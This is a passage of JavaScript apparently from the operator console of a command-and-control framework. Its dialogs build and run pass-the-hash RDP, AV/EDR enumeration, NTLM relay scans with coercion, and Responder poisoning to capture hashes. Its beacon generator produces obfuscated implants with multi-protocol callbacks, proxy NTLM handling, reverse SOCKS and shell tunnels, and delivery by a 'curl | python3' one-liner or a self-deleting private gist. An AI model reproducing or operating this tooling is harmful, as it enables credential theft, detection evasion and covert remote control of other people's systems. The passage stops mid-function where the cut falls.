    +'<p style="font-size:11px;color:var(--text2);margin:0 0 12px">Scans a remote host via SMB using Impacket — detects installed AV/EDR via LsarLookupNames (unprivileged), named pipes, and SCM.</p>'
    +'<div class="avenum-form">'
    +'<label>Target <input id="ave-target" placeholder="10.0.0.5"></label>'
    +'<label>Domain <input id="ave-domain" placeholder="." value="."></label>'
    +'<label>Username <input id="ave-user" placeholder="guest"></label>'
    +'<label>Password / Hash <input id="ave-pass" type="password" placeholder="(empty for null session)"></label>'
    +'<label class="ave-check"><input type="checkbox" id="ave-hash"> Pass-the-Hash (NTLM hash)</label>'
    +'<button class="ave-run" onclick="runAvEnumRemote()">'+ico("shield")+' Scan</button>'
    +'</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
}

async function runAvEnumRemote(){
  const target = document.getElementById("ave-target")?.value?.trim();
  if(!target){ toast("warn","AV Enum","Enter target IP/hostname",3000); return; }
  const domain = document.getElementById("ave-domain")?.value?.trim() || ".";
  const user = document.getElementById("ave-user")?.value?.trim() || "";
  const pass = document.getElementById("ave-pass")?.value || "";
  const useHash = document.getElementById("ave-hash")?.checked || false;
  document.querySelector(".loot-overlay")?.remove();
  toast("info","AV Enum","Scanning "+target+"...",4000);
  await api("/api/server/avenum", {
    method:"POST",
    body:JSON.stringify({target, username:user, password:pass, domain, use_hash:useHash})
  });
  openPanel("AV/EDR: "+target, '<div class="t-pending">Enumerating endpoint protection on '+esc(target)+'...</div>');
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(() => pollServerExec("avenum"), 2000);
}

// ── RDP / VNC dialog (runs on Teamserver, opens window) ──
function showRdpDialog(){
  document.getElementById("ipk-menu")?.remove();
  document.getElementById("nxc-menu")?.remove();
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target===overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel";
  panel.style.minWidth = "380px";
  panel.innerHTML = '<h2>'+ico("display")+' Remote Desktop / VNC</h2>'
    +'<button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">'+ico("close")+'</button>'
    +'<p style="font-size:11px;color:var(--text2);margin:0 0 12px">Launches xfreerdp or VNC viewer on the Teamserver. Supports Pass-the-Hash via xfreerdp /pth flag.</p>'
    +'<div class="avenum-form">'
    +'<label>Mode <select id="rdp-mode" style="padding:6px 8px;background:var(--bg2);color:var(--text);border:1px solid var(--border);border-radius:4px;font-size:12px">'
    +'<option value="xfreerdp">xfreerdp (RDP + Pass-the-Hash)</option>'
    +'<option value="vnc">VNC Viewer</option>'
    +'</select></label>'
    +'<label>Target <input id="rdp-target" placeholder="10.0.0.5"></label>'
    +'<label>Port <input id="rdp-port" placeholder="3389 (RDP) / 5900 (VNC)"></label>'
    +'<label>Domain <input id="rdp-domain" placeholder="." value="."></label>'
    +'<label>Username <input id="rdp-user" placeholder="Administrator"></label>'
    +'<label>Password / NTLM Hash <input id="rdp-pass" type="password" placeholder="password or aad3b435b51404eeaad3b435b51404ee:hash"></label>'
    +'<label class="ave-check"><input type="checkbox" id="rdp-hash"> Pass-the-Hash (NTLM)</label>'
    +'<label class="ave-check"><input type="checkbox" id="rdp-fullscreen"> Fullscreen</label>'
    +'<label class="ave-check"><input type="checkbox" id="rdp-cert" checked> Ignore certificate warnings</label>'
    +'<button class="ave-run" onclick="launchRdpSession()">'+ico("display")+' Connect</button>'
    +'</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
}

async function launchRdpSession(){
  const target = document.getElementById("rdp-target")?.value?.trim();
  if(!target){ toast("warn","RDP/VNC","Enter target IP/hostname",3000); return; }
  const mode = document.getElementById("rdp-mode")?.value || "xfreerdp";
  const port = document.getElementById("rdp-port")?.value?.trim() || "";
  const domain = document.getElementById("rdp-domain")?.value?.trim() || ".";
  const user = document.getElementById("rdp-user")?.value?.trim() || "";
  const pass = document.getElementById("rdp-pass")?.value || "";
  const useHash = document.getElementById("rdp-hash")?.checked || false;
  const fullscreen = document.getElementById("rdp-fullscreen")?.checked || false;
  const ignoreCert = document.getElementById("rdp-cert")?.checked || true;
  document.querySelector(".loot-overlay")?.remove();
  toast("info","RDP/VNC","Launching "+mode+" to "+target+"...",4000);
  const resp = await api("/api/server/rdp", {
    method:"POST",
    body:JSON.stringify({target, mode, username:user, password:pass, domain, use_hash:useHash, port, fullscreen, ignore_cert:ignoreCert})
  });
  if(resp && resp.status === "launched"){
    toast("ok","RDP/VNC","Window opened: "+mode+" → "+target,5000);
  } else if(resp && resp.error){
    toast("error","RDP/VNC",resp.error,6000);
  }
}

// ── RelayKing dialog ──
function showRelayKingDialog(){
  document.getElementById("ipk-menu")?.remove();
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target===overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel";
  panel.style.minWidth = "420px";
  panel.innerHTML = '<h2>'+ico("crown")+' RelayKing — NTLM Relay Audit</h2>'
    +'<button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">'+ico("close")+'</button>'
    +'<p style="font-size:11px;color:var(--text2);margin:0 0 12px">Scans for NTLM relay opportunities across SMB, LDAP, HTTP, MSSQL. Identifies signing, EPA, channel binding, Ghost SPNs, NTLMv1.</p>'
    +'<div class="avenum-form">'
    +'<label>Target(s) <input id="rk-target" placeholder="10.0.0.0/24, hostname, or IP range"></label>'
    +'<label>Domain <input id="rk-domain" placeholder="domain.local"></label>'
    +'<label>DC IP <input id="rk-dcip" placeholder="(for --audit / Kerberos)"></label>'
    +'<div style="display:flex;gap:8px">'
    +'<label style="flex:1">Username <input id="rk-user" placeholder="user"></label>'
    +'<label style="flex:1">Password <input id="rk-pass" type="password" placeholder="pass"></label>'
    +'</div>'
    +'<div class="nxc-section" style="padding:8px 0 4px">Protocols</div>'
    +'<div style="display:flex;gap:8px;flex-wrap:wrap;font-size:11px">'
    +'<label class="ave-check"><input type="checkbox" id="rk-smb" checked> SMB</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-ldap" checked> LDAP</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-ldaps" checked> LDAPS</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-http"> HTTP</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-https"> HTTPS</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-mssql"> MSSQL</label>'
    +'</div>'
    +'<div class="nxc-section" style="padding:8px 0 4px">Options</div>'
    +'<div style="display:flex;gap:8px;flex-wrap:wrap;font-size:11px">'
    +'<label class="ave-check"><input type="checkbox" id="rk-audit"> --audit (all AD computers)</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-portscan"> --proto-portscan</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-ntlmv1"> --ntlmv1</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-genrelay" checked> --gen-relay-list</label>'
    +'<label class="ave-check"><input type="checkbox" id="rk-coerce"> --coerce-all</label>'
    +'</div>'
    +'<label>Threads <input id="rk-threads" value="10" style="width:60px"></label>'
    +'<label>Extra args <input id="rk-extra" placeholder="e.g. -vv --no-ghosts"></label>'
    +'<button class="ave-run" onclick="runRelayKing()">'+ico("crown")+' Run RelayKing</button>'
    +'</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
}

async function runRelayKing(){
  const target = document.getElementById("rk-target")?.value?.trim();
  const domain = document.getElementById("rk-domain")?.value?.trim();
  const dcip = document.getElementById("rk-dcip")?.value?.trim();
  const user = document.getElementById("rk-user")?.value?.trim();
  const pass = document.getElementById("rk-pass")?.value;
  const threads = document.getElementById("rk-threads")?.value?.trim() || "10";
  const extra = document.getElementById("rk-extra")?.value?.trim() || "";
  const audit = document.getElementById("rk-audit")?.checked;

  if(!target && !audit){ toast("warn","RelayKing","Enter target or enable --audit",3000); return; }

  const protos = [];
  if(document.getElementById("rk-smb")?.checked) protos.push("smb");
  if(document.getElementById("rk-ldap")?.checked) protos.push("ldap");
  if(document.getElementById("rk-ldaps")?.checked) protos.push("ldaps");
  if(document.getElementById("rk-http")?.checked) protos.push("http");
  if(document.getElementById("rk-https")?.checked) protos.push("https");
  if(document.getElementById("rk-mssql")?.checked) protos.push("mssql");

  let cmd = "python3 /opt/RelayKing/relayking.py";
  if(user) cmd += " -u " + user;
  if(pass) cmd += " -p '" + pass.replace(/'/g,"'\\''") + "'";
  if(domain) cmd += " -d " + domain;
  if(dcip) cmd += " --dc-ip " + dcip;
  if(!user && !pass) cmd += " --null-auth";
  if(protos.length) cmd += " --protocols " + protos.join(",");
  cmd += " --threads " + threads;
  if(audit) cmd += " --audit";
  if(document.getElementById("rk-portscan")?.checked) cmd += " --proto-portscan";
  if(document.getElementById("rk-ntlmv1")?.checked) cmd += " --ntlmv1";
  if(document.getElementById("rk-genrelay")?.checked) cmd += " --gen-relay-list /data/raccoon-c2/relay-targets.txt";
  if(document.getElementById("rk-coerce")?.checked) cmd += " --coerce-all";
  cmd += " -o plaintext";
  if(extra) cmd += " " + extra;
  if(target) cmd += " " + target;

  document.querySelector(".loot-overlay")?.remove();
  toast("info","RelayKing","Scanning for relay opportunities...",5000);
  await api("/api/server/exec", {
    method:"POST",
    body:JSON.stringify({cmd, tool:"relayking"})
  });
  openPanel("RelayKing", '<div class="t-pending">Running RelayKing relay audit...<br><span style="font-size:10px;color:var(--text2)">This may take several minutes for large subnets.</span></div>');
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(() => pollServerExec("relayking"), 3000);
}

// ── Responder dialog ──
function showResponderDialog(){
  document.getElementById("ipk-menu")?.remove();
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target===overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel";
  panel.style.minWidth = "400px";
  panel.innerHTML = '<h2>'+ico("antenna")+' Responder — LLMNR/NBT-NS/mDNS Poisoner</h2>'
    +'<button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">'+ico("close")+'</button>'
    +'<p style="font-size:11px;color:var(--text2);margin:0 0 12px">Poisons LLMNR, NBT-NS, and mDNS to capture Net-NTLM hashes. Use Analyze mode (-A) first to observe traffic without poisoning.</p>'
    +'<div class="avenum-form">'
    +'<label>Interface <input id="rsp-iface" placeholder="eth0" value="eth0"></label>'
    +'<div class="nxc-section" style="padding:8px 0 4px">Mode</div>'
    +'<div style="display:flex;gap:8px;flex-wrap:wrap;font-size:11px">'
    +'<label class="ave-check"><input type="radio" name="rsp-mode" value="analyze" checked> Analyze (-A, passive)</label>'
    +'<label class="ave-check"><input type="radio" name="rsp-mode" value="poison"> Poison (active)</label>'
    +'</div>'
    +'<div class="nxc-section" style="padding:8px 0 4px">Options</div>'
    +'<div style="display:flex;gap:8px;flex-wrap:wrap;font-size:11px">'
    +'<label class="ave-check"><input type="checkbox" id="rsp-wpad"> WPAD proxy (-w)</label>'
    +'<label class="ave-check"><input type="checkbox" id="rsp-force-wpad"> Force WPAD auth (-F)</label>'
    +'<label class="ave-check"><input type="checkbox" id="rsp-verbose"> Verbose (-v)</label>'
    +'</div>'
    +'<label>Extra args <input id="rsp-extra" placeholder="e.g. --lm --disable-ess"></label>'
    +'<button class="ave-run" onclick="runResponder()">'+ico("antenna")+' Start Responder</button>'
    +'<div class="nxc-note" style="margin-top:8px">'+ico("warn")+' Poison mode will actively intercept network traffic. Use Analyze first. Requires host networking (--net=host).</div>'
    +'</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
}

async function runResponder(){
  const iface = document.getElementById("rsp-iface")?.value?.trim() || "eth0";
  const mode = document.querySelector('input[name="rsp-mode"]:checked')?.value || "analyze";
  const extra = document.getElementById("rsp-extra")?.value?.trim() || "";

  let cmd = "python3 /opt/Responder/Responder.py -I " + iface;
  if(mode === "analyze") cmd += " -A";
  if(document.getElementById("rsp-wpad")?.checked) cmd += " -w";
  if(document.getElementById("rsp-force-wpad")?.checked) cmd += " -F";
  if(document.getElementById("rsp-verbose")?.checked) cmd += " -v";
  if(extra) cmd += " " + extra;

  document.querySelector(".loot-overlay")?.remove();
  toast("info","Responder","Starting in " + mode + " mode on " + iface,4000);
  await api("/api/server/exec", {
    method:"POST",
    body:JSON.stringify({cmd, tool:"responder"})
  });
  openPanel("Responder ("+mode+")", '<div class="t-pending">Responder running in '+esc(mode)+' mode on '+esc(iface)+'...<br><span style="font-size:10px;color:var(--text2)">Capturing hashes... Poll results below.</span></div>');
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(() => pollServerExec("responder"), 3000);
}

// ── Beacon Generator ──

// The callback a new beacon should use, or "" when it cannot be known.
// cfg.host is the beacon socket's bind address, and a specific one is the
// answer. Bound to every interface, the page's own hostname is the only
// other clue -- and through the documented SSH tunnel that is localhost,
// which no remote beacon can reach. A beacon given it never registers and
// nothing says why, so a loopback page host gives "" rather than a guess.
function bgDefaultCallbackUrl(cfg, pageHost){
  const anyHost = h => !h || h==="0.0.0.0" || h==="::" || h==="[::]";
  const loopback = h => h==="localhost" || h==="::1" || h==="[::1]" || /^127\./.test(h);
  let host = anyHost(cfg.host) ? (loopback(pageHost) ? "" : pageHost) : cfg.host;
  if(!host) return "";
  if(host.includes(":") && host[0]!=="[") host = "["+host+"]";
  return (cfg.ssl ? "https" : "http")+"://"+host+":"+cfg.port+"/api/v1/beacon";
}

function beaconGenPrefillFrom(row){
  // A payload built for one listener, from the row the operator is
  // looking at. This closes the gap the console was built for: these are
  // the values the form asks an operator to type, and two of them -- a
  // DNS zone and an SMB pipe name -- were on no screen in this interface
  // before 2026-12-02, so the only way to read them was to open
  // raccoon.yaml. Nothing checked that what was typed matched what was
  // running, and a mismatch showed up as a beacon that never checked in.
  //
  // A wildcard bind never becomes a callback host. `0.0.0.0` is where the
  // listener listens, not an address a target can reach; a payload built
  // with it never registers and nothing says why. The page's own hostname
  // is the better guess, and it is the one `bgDefaultCallbackUrl` already
  // makes for the server's own socket, for this reason.
  const settings = row.settings || {};
  const wildcard = h => !h || h === "0.0.0.0" || h === "::" || h === "[::]"
                         || h === "*";
  let host = wildcard(row.bind_host) ? location.hostname : row.bind_host;
  if(host && host.indexOf(":") >= 0 && host[0] !== "[") host = "[" + host + "]";
  const prefill = {transport: row.transport};
  if(row.transport === "https"){
    prefill.callback_url = (location.protocol === "https:" ? "https" : "http")
      + "://" + host + ":" + row.bind_port + "/api/v1/beacon";
  } else if(row.transport === "dns"){
    prefill.dns_domain = settings.zone || "";
    prefill.dns_resolver = host;
  } else if(row.transport === "smb"){
    prefill.smb_pipe = settings.pipe_name || "msrpc_6e2f";
    prefill.smb_server = host;
  } else if(row.transport === "quic"){
    prefill.quic_server = host + ":" + row.bind_port;
  }
  return prefill;
}

function beaconGenApply(prefill){
  const set = (id, value) => {
    const el = document.getElementById(id);
    if(el && value) el.value = value;
  };
  const tick = (id, on) => {
    const el = document.getElementById(id);
    if(el) el.checked = !!on;
  };
  ["https", "dns", "smb", "quic"].forEach(name => {
    tick("bg-proto-" + name, name === prefill.transport);
  });
  set("bg-url", prefill.callback_url);
  set("bg-dns-domain", prefill.dns_domain);
  set("bg-dns-resolver", prefill.dns_resolver);
  set("bg-smb-pipe", prefill.smb_pipe);
  set("bg-smb-server", prefill.smb_server);
  set("bg-quic-server", prefill.quic_server);
  bgProtoChanged();
}

async function showBeaconGen(prefill){
  const cfg = await api("/api/server/config");
  const gistCheck = await api("/api/server/beacon-gist/check");
  const defaultUrl = bgDefaultCallbackUrl(cfg, location.hostname);
  const ghOk = gistCheck.available;
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target===overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel";
  panel.style.minWidth = "480px";
  panel.style.maxWidth = "600px";
  panel.innerHTML = '<h2>'+ico("rocket")+' Beacon Generator</h2>'
    +'<button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">'+ico("close")+'</button>'
    +'<p style="font-size:11px;color:var(--text2);margin:0 0 12px">Generate an obfuscated Python beacon payload. Multiple compression and encoding layers make static detection harder.</p>'
    +'<div class="avenum-form">'
    +'<div class="nxc-section" style="padding:8px 0 4px">Transport Protocols</div>'
    +'<div class="bgen-protocols">'
    +'<label class="bgen-proto-label"><input type="checkbox" id="bg-proto-https" checked onchange="bgProtoChanged()"> <span>HTTPS</span></label>'
    +'<label class="bgen-proto-label"><input type="checkbox" id="bg-proto-dns" onchange="bgProtoChanged()"> <span>DNS</span></label>'
    +'<label class="bgen-proto-label"><input type="checkbox" id="bg-proto-smb" onchange="bgProtoChanged()"> <span>SMB</span></label>'
    +'<label class="bgen-proto-label"><input type="checkbox" id="bg-proto-quic" onchange="bgProtoChanged()"> <span>QUIC</span></label>'
    +'</div>'
    +'<div id="bg-proto-https-opts" class="bgen-proto-opts">'
    +'<label>C2 Callback URL <input id="bg-url" value="'+esc(defaultUrl)+'" placeholder="https://c2.example.com:8443/api/v1/beacon"></label>'
    +(defaultUrl ? '' : '<p id="bg-url-note" style="font-size:10px;color:var(--yellow);margin:2px 0 6px">'+ico("warn")+' Not prefilled: this page is open on loopback, e.g. through an SSH tunnel, so it cannot tell which address beacons can reach. Enter the C2 host as the targets see it, port '+esc(String(cfg.port))+'.</p>')
    +'</div>'
    +'<div id="bg-proto-dns-opts" class="bgen-proto-opts" style="display:none">'
    +'<label>DNS Domain <input id="bg-dns-domain" placeholder="c2.example.com"></label>'
    +'<label>DNS Resolver <input id="bg-dns-resolver" value="8.8.8.8" placeholder="8.8.8.8"></label>'
    +'</div>'
    +'<div id="bg-proto-smb-opts" class="bgen-proto-opts" style="display:none">'
    +'<label>SMB Pipe Name <input id="bg-smb-pipe" value="msrpc_6e2f" placeholder="msrpc_6e2f"></label>'
    +'<label>SMB Server (IP) <input id="bg-smb-server" placeholder="10.0.0.1 (parent beacon or C2)"></label>'
    +'</div>'
    +'<div id="bg-proto-quic-opts" class="bgen-proto-opts" style="display:none">'
    +'<label>QUIC Server <input id="bg-quic-server" placeholder="c2.example.com:4433"></label>'
    +'</div>'
    +'<p class="bgen-proto-note" id="bg-proto-note">Primary: HTTPS · Fallback order follows checkbox sequence</p>'
    +'<label>Encryption Key (base64) <input id="bg-key" value="'+esc(cfg.enc_key)+'" placeholder="auto-filled from server config"></label>'
    +'<div style="display:flex;gap:8px">'
    +'<label style="flex:1">Interval (sec) <input id="bg-interval" value="300" type="number" min="10" max="86400"></label>'
    +'<label style="flex:1">Jitter (%) <input id="bg-jitter" value="20" type="number" min="0" max="90"></label>'
    +'</div>'
    +'<div class="bgen-layers">'
    +'<span style="font-size:11px;color:var(--text2);white-space:nowrap">Obfuscation Layers</span>'
    +'<input type="range" id="bg-layers" min="1" max="6" value="3" oninput="document.getElementById(\'bg-lval\').textContent=this.value">'
    +'<span class="bgen-lval" id="bg-lval">3</span>'
    +'</div>'
    +'<div class="nxc-section" style="padding:8px 0 4px">Egress Proxy</div>'
    +'<label>Proxy Mode <select id="bg-proxy-mode" onchange="bgProxyChanged()">'
    +'<option value="auto" selected>Auto-discover (env, registry, PAC/WPAD)</option>'
    +'<option value="manual">Manual URL</option>'
    +'<option value="none">Direct connection</option>'
    +'</select></label>'
    +'<div id="bg-proxy-url-opts" style="display:none">'
    +'<label>Proxy URL <input id="bg-proxy-url" placeholder="http://proxy.corp.local:8080"></label>'
    +'</div>'
    +'<label class="ave-check" style="margin-top:4px"><input type="checkbox" id="bg-ntlm" onchange="bgProxyChanged()"> NTLM proxy authentication</label>'
    +'<div id="bg-ntlm-opts" style="display:none">'
    +'<p style="font-size:10px;color:var(--text2);margin:2px 0 6px">Starts a loopback CONNECT relay on the target that performs the NTLMv2 handshake. Use when the proxy demands NTLM and the account is in a different AD domain.</p>'
    +'<div style="display:flex;gap:8px">'
    +'<label style="flex:2">Upstream Proxy Host <input id="bg-ntlm-host" placeholder="empty = auto-discovered"></label>'
    +'<label style="flex:1">Port <input id="bg-ntlm-port" value="8080" type="number" min="1" max="65535"></label>'
    +'</div>'
    +'<div style="display:flex;gap:8px">'
    +'<label style="flex:1">Domain <input id="bg-ntlm-domain" placeholder="CORP (or use CORP\\user below)"></label>'
    +'<label style="flex:1">Workstation <input id="bg-ntlm-ws" placeholder="empty = target hostname"></label>'
    +'</div>'
    +'<div style="display:flex;gap:8px">'
    +'<label style="flex:1">Username <input id="bg-ntlm-user" placeholder="alice or CORP\\alice"></label>'
    +'<label style="flex:1">Password <input id="bg-ntlm-pass" type="password" placeholder="password"></label>'
    +'</div>'
    +'</div>'
    +'<div class="nxc-section" style="padding:8px 0 4px">Tunnel</div>'
    +'<label class="ave-check"><input type="checkbox" id="bg-tunnel" onchange="bgTunnelChanged()"> Carry a tunnel: SOCKS and shell ports back through this build</label>'
    +'<div id="bg-tunnel-opts" style="display:none">'
    +'<p style="font-size:10px;color:var(--text2);margin:2px 0 6px">The implant dials out to the tunnel server on a single port, which serves the command channel and every relay. Its identity and key are minted for this build and registered before it is delivered.</p>'
    +'<div style="display:flex;gap:8px">'
    +'<label style="flex:2">Tunnel Server <input id="bg-tunnel-server" placeholder="bare hostname or IP, as the target can reach it"></label>'
    +'<label style="flex:1">Port <input id="bg-tunnel-port" type="number" min="1" max="65535" placeholder="1-65535"></label>'
    +'</div>'
    +'<label>Keepalive (sec) <input id="bg-tunnel-keepalive" type="number" placeholder="empty = the endpoint default"></label>'
    +'<label class="ave-check" style="margin-top:4px"><input type="checkbox" id="bg-tunnel-slow"> Allow slow crypto</label>'
    +'<p style="font-size:10px;color:var(--yellow);margin:2px 0 6px">'+ico("warn")+' A host with no libcrypto runs AES-256-GCM in pure Python at roughly 50-200 KB/s. Without this the endpoint refuses to start there; with it the tunnel runs, slowly, and every session reads like a slow network.</p>'
    +'</div>'
    +'<div class="nxc-section" style="padding:8px 0 4px">Delivery Method</div>'
    +'<div class="bgen-delivery">'
    +'<label class="bgen-dlabel"><input type="radio" name="bg-delivery" value="inline" checked> <span>Inline one-liner</span></label>'
    +'<label class="bgen-dlabel'+(ghOk?'':' disabled')+'"><input type="radio" name="bg-delivery" value="gist"'+(ghOk?'':' disabled')+'> <span>GitHub Gist'+(ghOk?' '+ico("check"):' (gh CLI not available)')+'</span></label>'
    +'</div>'
    +'<div id="bg-gist-opts" style="display:none">'
    +'<label>Gist filename <input id="bg-gist-fn" value="update.py" placeholder="update.py"></label>'
    +'<p style="font-size:10px;color:var(--text2);margin:2px 0 0">Creates a private gist. Auto-deletes when an agent connects.</p>'
    +'</div>'
    +'<div style="display:flex;gap:8px;align-items:center">'
    +'<button class="ave-run" style="flex:1" onclick="runBeaconGen()">'+ico("rocket")+' Generate Payload</button>'
    +'<button class="c2pe-profile-btn" style="padding:6px 12px;border-radius:4px;cursor:pointer;font-size:11px;border:1px solid;background:none;font-family:inherit" onclick="showC2ProfileEditor()">'+ico("shield")+' C2 Profile</button>'
    +'<span id="bg-profile-status" style="font-size:9px;color:var(--text2)"></span>'
    +'</div>'
    +'<div id="bg-result"></div>'
    +'<button class="bgen-flow-toggle" onclick="this.classList.toggle(\'open\')"><span class="chevron">'+ico("chevron")+'</span> Pipeline Flow</button>'
    +'<div class="bgen-flow-wrap"><div class="bflow">'
    +'<div class="bflow-node active"><span class="bflow-icon">'+ico('rocket')+'</span><div class="bflow-body"><div class="bflow-title">Beacon Generator</div><div class="bflow-desc">Configure URL, key, interval, jitter, obfuscation layers</div></div></div>'
    +'<div class="bflow-arrow"><div class="bflow-arrow-line"></div><svg width="8" height="6"><path d="M4 6L0 0h8z" fill="currentColor" opacity="0.3"/></svg></div>'
    +'<div class="bflow-node profile" onclick="showC2ProfileEditor()"><span class="bflow-icon">'+ico('shield')+'</span><div class="bflow-body"><div class="bflow-title">C2 Profile Editor</div><div class="bflow-desc">Syntax highlighting, tutorial, linter — click to open</div></div></div>'
    +'<div class="bflow-arrow"><div class="bflow-arrow-line"></div><svg width="8" height="6"><path d="M4 6L0 0h8z" fill="currentColor" opacity="0.3"/></svg></div>'
    +'<div class="bflow-or"><div class="bflow-or-line"></div><span class="bflow-or-badge">3 input paths</span><div class="bflow-or-line"></div></div>'
    +'<div class="bflow-arrow"><svg width="8" height="6"><path d="M4 6L0 0h8z" fill="currentColor" opacity="0.3"/></svg></div>'
    +'<div class="bflow-split">'
    +'<div class="bflow-node"><span class="bflow-icon">'+ico('doc')+'</span><div class="bflow-body"><div class="bflow-title">Template</div><div class="bflow-desc">Azure/CDN preset</div></div></div>'
    +'<div class="bflow-node burp" onclick="showC2ProfileEditor();setTimeout(showBurpImport,300)"><span class="bflow-icon">'+ico('search')+'</span><div class="bflow-body"><div class="bflow-title">Burp Import</div><div class="bflow-desc">Paste raw HTTP</div></div></div>'
    +'<div class="bflow-node"><span class="bflow-icon">'+ico('pencil')+'</span><div class="bflow-body"><div class="bflow-title">Manual</div><div class="bflow-desc">Write profile</div></div></div>'
    +'</div>'
    +'<div class="bflow-arrow"><div class="bflow-arrow-line"></div><svg width="8" height="6"><path d="M4 6L0 0h8z" fill="currentColor" opacity="0.3"/></svg></div>'
    +'<div class="bflow-node lint"><span class="bflow-icon">'+ico('bolt')+'</span><div class="bflow-body"><div class="bflow-title">Lint &amp; Validate</div><div class="bflow-desc">Syntax, braces, transforms, required fields</div></div></div>'
    +'<div class="bflow-arrow"><div class="bflow-arrow-line"></div><svg width="8" height="6"><path d="M4 6L0 0h8z" fill="currentColor" opacity="0.3"/></svg></div>'
    +'<div class="bflow-node gen"><span class="bflow-icon">'+ico('target')+'</span><div class="bflow-body"><div class="bflow-title">Generate Payload</div><div class="bflow-desc">Multi-layer obfuscation → inline or GitHub Gist</div></div></div>'
    +'<div class="bflow-arrow"><div class="bflow-arrow-line"></div><svg width="8" height="6"><path d="M4 6L0 0h8z" fill="currentColor" opacity="0.3"/></svg></div>'
    +'<div class="bflow-or"><div class="bflow-or-line"></div><span class="bflow-or-badge">delivery</span><div class="bflow-or-line"></div></div>'
    +'<div class="bflow-arrow"><svg width="8" height="6"><path d="M4 6L0 0h8z" fill="currentColor" opacity="0.3"/></svg></div>'
    +'<div class="bflow-split">'
    +'<div class="bflow-node gen"><span class="bflow-icon">'+ico('clipboard')+'</span><div class="bflow-body"><div class="bflow-title">Inline</div><div class="bflow-desc">curl | python3</div></div></div>'
    +'<div class="bflow-node gen"><span class="bflow-icon">'+ico('link')+'</span><div class="bflow-body"><div class="bflow-title">GitHub Gist</div><div class="bflow-desc">Private, auto-delete</div></div></div>'
    +'</div>'
    +'</div></div>'
    +'</div>';
  overlay.appendChild(panel);
  document.body.appendChild(overlay);
  // Applied after the form is on the page and never woven into the
  // markup above: a generator opened from the header has to be
  // exactly the generator it was.
  if(prefill) beaconGenApply(prefill);
  document.querySelectorAll('input[name="bg-delivery"]').forEach(r => {
    r.addEventListener("change", () => {
      document.getElementById("bg-gist-opts").style.display = r.value==="gist" && r.checked ? "block" : "none";
    });
  });
  api("/api/server/c2-profile/active").then(d => {
    const el = document.getElementById("bg-profile-status");
    if(!el) return;
    if(d.active){
      const cfg = d.config || {};
      const nGet = (cfg.http_get?.uris||[]).length;
      const nPost = (cfg.http_post?.uris||[]).length;
      el.innerHTML = '<span style="color:var(--green)">'+ico("check")+' Profile active</span>';
      if(nGet||nPost) el.innerHTML += ` (${nGet+nPost} URIs)`;
    } else {
      el.textContent = "No profile — using default evasion";
    }
  }).catch(()=>{});
}

function bgProtoChanged(){
  const protos = ["https","dns","smb","quic"];
  const active = [];
  protos.forEach(p => {
    const cb = document.getElementById("bg-proto-"+p);
    const opts = document.getElementById("bg-proto-"+p+"-opts");
    if(opts) opts.style.display = cb?.checked ? "block" : "none";
    if(cb?.checked) active.push(p.toUpperCase());
  });
  const note = document.getElementById("bg-proto-note");
  if(note){
    if(active.length===0) note.innerHTML = ico("warn")+" Select at least one transport protocol";
    else if(active.length===1) note.textContent = "Channel: "+active[0];
    else note.textContent = "Primary: "+active[0]+" · Fallback: "+active.slice(1).join(" → ");
  }
}

function bgCollectProtos(){
  const p = {};
  if(document.getElementById("bg-proto-https")?.checked){
    p.https = {enabled:true, callback_url:document.getElementById("bg-url")?.value?.trim()||"", verify_ssl:false};
  }
  if(document.getElementById("bg-proto-dns")?.checked){
    p.dns = {enabled:true, domain:document.getElementById("bg-dns-domain")?.value?.trim()||"", resolver:document.getElementById("bg-dns-resolver")?.value?.trim()||"8.8.8.8"};
  }
  if(document.getElementById("bg-proto-smb")?.checked){
    p.smb = {enabled:true, pipe_name:document.getElementById("bg-smb-pipe")?.value?.trim()||"msrpc_6e2f", server:document.getElementById("bg-smb-server")?.value?.trim()||""};
  }
  if(document.getElementById("bg-proto-quic")?.checked){
    p.quic = {enabled:true, server:document.getElementById("bg-quic-server")?.value?.trim()||""};
  }
  return p;
}

function bgProxyChanged(){
  const mode = document.getElementById("bg-proxy-mode")?.value || "auto";
  const urlOpts = document.getElementById("bg-proxy-url-opts");
  if(urlOpts) urlOpts.style.display = mode==="manual" ? "block" : "none";
  const ntlmOpts = document.getElementById("bg-ntlm-opts");
  const ntlmCb = document.getElementById("bg-ntlm");
  if(ntlmCb) ntlmCb.disabled = mode==="none";
  if(ntlmOpts) ntlmOpts.style.display = (ntlmCb?.checked && mode!=="none") ? "block" : "none";
}

function bgCollectProxy(){
  const mode = document.getElementById("bg-proxy-mode")?.value || "auto";
  const ntlmOn = !!document.getElementById("bg-ntlm")?.checked && mode!=="none";
  return {
    mode: mode,
    url: document.getElementById("bg-proxy-url")?.value?.trim() || "",
    ntlm: {
      enabled: ntlmOn,
